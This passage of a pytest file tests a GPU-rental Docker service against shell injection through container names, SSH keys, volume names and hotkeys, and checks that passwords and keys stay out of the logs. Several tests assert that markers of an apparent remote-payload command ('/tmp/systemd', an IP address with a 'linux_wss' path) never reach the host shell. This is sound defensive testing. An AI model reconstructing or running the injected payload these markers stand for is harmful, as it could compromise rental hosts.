        "HOSTILE_ENV",
        "LIUM_VOLUME_PATH",
        "MULTILINE_ENV",
        "NVIDIA_DRIVER_CAPABILITIES",
    ]

    add_key_extra = _sdk_log_extra(
        caplog,
        operation="exec_add_authorized_keys",
        status="succeeded",
    )
    assert add_key_extra["stdin_bytes"] == len(f"{HOSTILE_PUBLIC_KEY}\n".encode())
    assert add_key_extra["stdout_len"] == 0
    assert add_key_extra["stderr_len"] == 0

    serialized = json.dumps(sdk_extras, default=str)
    assert HOSTILE_PASSWORD not in serialized
    assert HOSTILE_PUBLIC_KEY not in serialized
    assert HOSTILE_ENV_VALUE not in serialized

    all_log_content = json.dumps(
        {
            "messages": [record.getMessage() for record in caplog.records],
            "extras": [
                getattr(record.msg, "extra", {})
                for record in caplog.records
            ],
        },
        default=str,
    )
    assert HOSTILE_PASSWORD not in all_log_content


class NonZeroExecRentalDockerClient:
    async def exec_in_container(self, spec) -> ContainerExecResult:
        return ContainerExecResult(
            exit_status=7,
            stdout="stdout details",
            stderr="stderr details",
        )


@pytest.mark.asyncio
async def test_sdk_exec_logs_exit_status_stdout_and_stderr_lengths(
    docker_service,
    caplog,
):
    with caplog.at_level(logging.WARNING, logger="services.rental_docker_observability"):
        error = await docker_service.add_environment_variables_with_rental_docker(
            docker_client=NonZeroExecRentalDockerClient(),
            container_name="pod_logs",
            environment={"APP_MODE": "prod"},
            log_tag="test",
            log_extra={"pod_id": "pod-id", "miner_hotkey": "miner-hotkey"},
        )

    assert error == "exit_status=7; stderr=stderr details; stdout=stdout details"
    failed_extra = _sdk_log_extra(
        caplog,
        operation="exec_append_environment",
        status="failed",
    )
    assert failed_extra["host_shell_command"] is False
    assert failed_extra["container_name"] == "pod_logs"
    assert failed_extra["exit_status"] == 7
    assert failed_extra["stdout"] == "stdout details"
    assert failed_extra["stderr"] == "stderr details"
    assert failed_extra["stdout_len"] == len("stdout details")
    assert failed_extra["stderr_len"] == len("stderr details")


@pytest.mark.asyncio
async def test_add_ssh_key_writes_public_keys_as_stdin_data(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
):
    ssh_client = RecordingSSHClient()
    _patch_common(monkeypatch, docker_service, ssh_client)
    payload = AddSshPublicKeyRequest(
        miner_hotkey="miner-hotkey",
        executor_id=str(uuid4()),
        pod_id="pod-id",
        workload_kind=WorkloadKind.CUSTOMER_RENTAL,
        container_name=HOSTILE_CONTAINER_NAME,
        user_public_keys=[HOSTILE_PUBLIC_KEY],
    )

    await docker_service.add_ssh_key(
        payload,
        executor_info,
        keypair,
        "encrypted-private-key",
    )

    docker_client = docker_service.rental_docker_client_factory.client
    assert len(docker_client.exec_specs) == 1
    spec = docker_client.exec_specs[0]
    _assert_markers_not_in_host_shell(
        ssh_client.commands,
        ["/tmp/systemd", "203.23.128.30:443/linux_wss"],
    )
    assert spec.container_name == HOSTILE_CONTAINER_NAME
    assert HOSTILE_PUBLIC_KEY not in " ".join(spec.argv)
    assert spec.stdin == f"{HOSTILE_PUBLIC_KEY}\n"


@pytest.mark.asyncio
async def test_remove_ssh_key_writes_public_keys_as_stdin_data(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
):
    ssh_client = RecordingSSHClient()
    _patch_common(monkeypatch, docker_service, ssh_client)
    payload = RemoveSshPublicKeysRequest(
        miner_hotkey="miner-hotkey",
        executor_id=str(uuid4()),
        pod_id="pod-id",
        workload_kind=WorkloadKind.CUSTOMER_RENTAL,
        container_name=HOSTILE_CONTAINER_NAME,
        user_public_keys=[HOSTILE_PUBLIC_KEY],
    )

    await docker_service.remove_ssh_keys(
        payload,
        executor_info,
        keypair,
        "encrypted-private-key",
    )

    docker_client = docker_service.rental_docker_client_factory.client
    assert len(docker_client.exec_specs) == 1
    spec = docker_client.exec_specs[0]
    _assert_markers_not_in_host_shell(
        ssh_client.commands,
        ["CONTAINER_MARKER", "/tmp/systemd", "203.23.128.30:443/linux_wss"],
    )
    assert spec.container_name == HOSTILE_CONTAINER_NAME
    assert HOSTILE_PUBLIC_KEY not in " ".join(spec.argv)
    assert spec.stdin == f"{HOSTILE_PUBLIC_KEY}\n"


@pytest.mark.asyncio
async def test_lifecycle_operations_pass_container_names_as_sdk_data(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
):
    ssh_client = RecordingSSHClient()
    retried_commands = []

    async def retry_capture(ssh_client, command, *args, **kwargs):
        retried_commands.append(command)

    _patch_common(monkeypatch, docker_service, ssh_client)
    monkeypatch.setattr("services.docker_service.retry_ssh_command", retry_capture)
    monkeypatch.setattr(docker_service, "_cleanup_custom_build_artifacts", AsyncMock())
    monkeypatch.setattr(
        docker_service,
        "install_open_ssh_server_and_start_ssh_service_with_rental_docker",
        AsyncMock(return_value=True),
    )
    docker_service.redis_service.remove_rented_machine = AsyncMock()

    await docker_service.start_container(
        _lifecycle_payload(ContainerStartRequest, container_name=HOSTILE_CONTAINER_NAME),
        executor_info,
        keypair,
        "encrypted-private-key",
    )
    await docker_service.stop_container(
        _lifecycle_payload(ContainerStopRequest, container_name=HOSTILE_CONTAINER_NAME),
        executor_info,
        keypair,
        "encrypted-private-key",
    )
    await docker_service.delete_container(
        ContainerDeleteRequest(
            miner_hotkey="miner-hotkey",
            executor_id=str(uuid4()),
            pod_id="pod-id",
            workload_kind=WorkloadKind.CUSTOMER_RENTAL,
            container_name=HOSTILE_CONTAINER_NAME,
            local_volume="volume_lifecycle",
        ),
        executor_info,
        keypair,
        "encrypted-private-key",
    )

    docker_client = docker_service.rental_docker_client_factory.client
    _assert_markers_not_in_host_shell(
        _all_host_commands(retried_commands, ssh_client),
        ["CONTAINER_MARKER"],
    )
    # the start runs the id read for that name (as SDK data too), not the name itself
    assert docker_client.started_containers == ["cid"]
    # two stops: the explicit stop_container call + the graceful stop inside
    # delete_container (DAH-2364)
    assert docker_client.stopped_containers == [HOSTILE_CONTAINER_NAME, HOSTILE_CONTAINER_NAME]
    assert docker_client.removed_containers == [
        {
            "container_name": HOSTILE_CONTAINER_NAME,
            "force": True,
            "remove_volumes": True,
        }
    ]
    # DAH-6314: no host-wide prune (it broke a renter's concurrent pull); only the pod's own image, by ID
    assert docker_client.removed_untagged_images == ["sha256:pod-image"]
    assert docker_client.removed_volumes == [
        {"volume_name": "volume_lifecycle", "force": False}
    ]


@pytest.mark.parametrize(
    "volume_kwargs",
    [
        {"local_volume": HOSTILE_VOLUME_NAME},
        {"external_volume": HOSTILE_VOLUME_NAME},
    ],
)
@pytest.mark.asyncio
async def test_delete_container_rejects_unsafe_volume_names_before_shell(
    docker_service,
    executor_info,
    keypair,
    volume_kwargs,
):
    payload = ContainerDeleteRequest(
        miner_hotkey="miner-hotkey",
        executor_id=str(uuid4()),
        pod_id="pod-id",
        workload_kind=WorkloadKind.CUSTOMER_RENTAL,
        container_name="pod_valid",
        **volume_kwargs,
    )

    result = await docker_service.delete_container(
        payload,
        executor_info,
        keypair,
        "encrypted-private-key",
    )

    assert isinstance(result, FailedContainerRequest)
    assert docker_service.rental_docker_client_factory.connect_calls == []


@pytest.mark.asyncio
async def test_check_container_running_quotes_hostile_container_name_filter(
    docker_service,
):
    ssh_client = RecordingSSHClient(stdout="container-id\n")

    assert await docker_service.check_container_running(
        ssh_client,
        HOSTILE_CONTAINER_NAME,
    )

    assert len(ssh_client.commands) == 1
    _assert_shell_arg_is_single_token(
        ssh_client.commands[0],
        f"name={HOSTILE_CONTAINER_NAME}",
    )
    assert "echo" not in shlex.split(ssh_client.commands[0])


@pytest.mark.asyncio
async def test_port_check_filters_quote_hostile_miner_hotkey(
    docker_service,
):
    ssh_client = RecordingSSHClient()

    result = await docker_service.wait_for_port_check_containers(
        executor_info=Mock(),
        miner_hotkey=HOSTILE_MINER_HOTKEY,
        keypair=Mock(),
        private_key="unused",
        ssh_client=ssh_client,
    )

    assert result == (False, "No port check containers found")
    assert len(ssh_client.commands) == 1
    _assert_shell_arg_is_single_token(
        ssh_client.commands[0],
        f"name=^container_{HOSTILE_MINER_HOTKEY}_",
    )
    assert "echo" not in shlex.split(ssh_client.commands[0])


@pytest.mark.asyncio
async def test_create_local_volume_rejects_unsafe_volume_name_before_shell(
    docker_service,
):
    ssh_client = RecordingSSHClient()
    docker_client = RecordingRentalDockerClient()

    with pytest.raises(ValueError):
        await docker_service.create_local_volume(
            ssh_client=ssh_client,
            docker_client=docker_client,
            local_volume=HOSTILE_VOLUME_NAME,
            log_tag="test",
            log_text="Creating volume",
            log_extra={},
        )

    assert ssh_client.commands == []
    assert docker_client.created_volumes == []


def _pod_host_key_commands(ssh_client):
    return [shlex.split(cmd) for cmd in ssh_client.commands if "pod_ssh_host_key" in cmd]


@pytest.mark.asyncio
async def test_create_container_installs_the_same_ssh_host_key_each_time_a_pod_is_created(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
):
    ssh_client = RecordingSSHClient()
    ssh_client.run = AsyncMock(wraps=ssh_client.run)
    _patch_create_harness(monkeypatch, docker_service, ssh_client)

    for _ in range(2):
        await docker_service.create_container(
            payload=_base_create_payload(),
            executor_info=executor_info,
            keypair=keypair,
            private_key="encrypted-private-key",
        )

    specs = _pod_host_key_commands(ssh_client)
    assert len(specs) == 2
    public_keys = {spec[-1] for spec in specs}
    assert len(public_keys) == 1
    assert next(iter(public_keys)).startswith("ssh-ed25519 ")
    calls = [c for c in ssh_client.run.call_args_list if "pod_ssh_host_key" in c.args[0]]
    assert all("OPENSSH PRIVATE KEY" in c.kwargs["input"] for c in calls)
    assert all("OPENSSH PRIVATE KEY" not in " ".join(spec) for spec in specs)


@pytest.mark.asyncio
async def test_create_container_skips_the_pod_ssh_host_key_without_a_master_secret(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
):
    ssh_client = RecordingSSHClient()
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    monkeypatch.setattr("services.docker_service.settings.VOLUME_MASTER_SECRET", None)

    await docker_service.create_container(
        payload=_base_create_payload(),
        executor_info=executor_info,
        keypair=keypair,
        private_key="encrypted-private-key",
    )

    assert _pod_host_key_commands(ssh_client) == []


@pytest.mark.asyncio
@pytest.mark.parametrize("rm_exit, plugin_removed", [(0, True), (1, False)])
async def test_a_refused_create_drops_the_s3fs_plugin_only_once_its_volume_is_gone(
    docker_service, rm_exit, plugin_removed
):
    # A volume still in use (rm fails) keeps its plugin, so a pod mounting it keeps its mount (jam_bot, lio#1579).
    ssh_client = RecordingSSHClient(exit_status=rm_exit)

    await docker_service._remove_host_volumes_of_refused_create(ssh_client, {}, None, "celium-volume-safe")

    assert any("docker volume rm celium-volume-safe" in c for c in ssh_client.commands)
    assert any("docker plugin rm s3fs-celium-volume-safe" in c for c in ssh_client.commands) is plugin_removed


def test_create_request_str_leaves_out_renter_supplied_values():
    # every create logs str(payload); renter-supplied env, commands, Dockerfile and password stay out
    payload = _base_create_payload(dockerfile_content="FROM scratch\nDOCKERFILE_MARKER")
    logged = str(payload)
    # markers, not whole values: repr escapes the newlines in the startup command
    for marker in ("ENV_MARKER", "Jtd7", "mney", "DOCKERFILE_MARKER"):
        assert marker not in logged
    assert payload.custom_options.environment["HOSTILE_ENV"] == HOSTILE_ENV_VALUE
    assert "HOSTILE_ENV" in payload.model_dump_json()


@pytest.mark.asyncio
@pytest.mark.parametrize("is_sysbox, sysctls", [(True, {}), (False, {"net.ipv4.conf.all.src_valid_mark": "1"})])
async def test_create_container_presets_src_valid_mark_only_for_runc_pods(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
    is_sysbox,
    sysctls,
):
    # a sysbox-runc restart that wrote this preset failed the pod when sysbox-fs did not expose the path yet
    ssh_client = RecordingSSHClient(stdout="sysbox:231072:65536" if is_sysbox else "")
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    payload = _base_create_payload(is_sysbox=is_sysbox)

    await docker_service.create_container(
        payload=payload,
        executor_info=executor_info,
        keypair=keypair,
        private_key="encrypted-private-key",
    )

    run_spec = docker_service.rental_docker_client_factory.client.run_specs[0]
    assert run_spec.sysctls == sysctls



@pytest.mark.asyncio
async def test_a_reported_host_key_that_builds_no_policy_is_refused(docker_service, executor_info, monkeypatch):
    # asyncssh reads known_hosts=None as "verify nothing": every rental SSH path would connect to any host
    from services.attestation_service import AttestationError, AttestationService

    monkeypatch.setattr("services.attestation_service.settings.TDX_VERIFIER_URL", None)
    docker_service.attestation_service = AttestationService()
    executor = executor_info.model_copy(update={"ssh_host_key": f"{executor_info.ssh_host_key}\nx"})

    with pytest.raises(AttestationError):
        await docker_service._prepare_known_hosts_policy(executor, None, {})


@pytest.mark.asyncio
async def test_a_node_that_reports_no_host_key_keeps_its_policy(docker_service, executor_info, monkeypatch):
    # backup/restore and Jupyter on a non-attested node without a key keep working; each caller decides
    from services.attestation_service import AttestationService

    monkeypatch.setattr("services.attestation_service.settings.TDX_VERIFIER_URL", None)
    docker_service.attestation_service = AttestationService()
    executor = executor_info.model_copy(update={"ssh_host_key": None})

    assert await docker_service._prepare_known_hosts_policy(executor, None, {}) is None
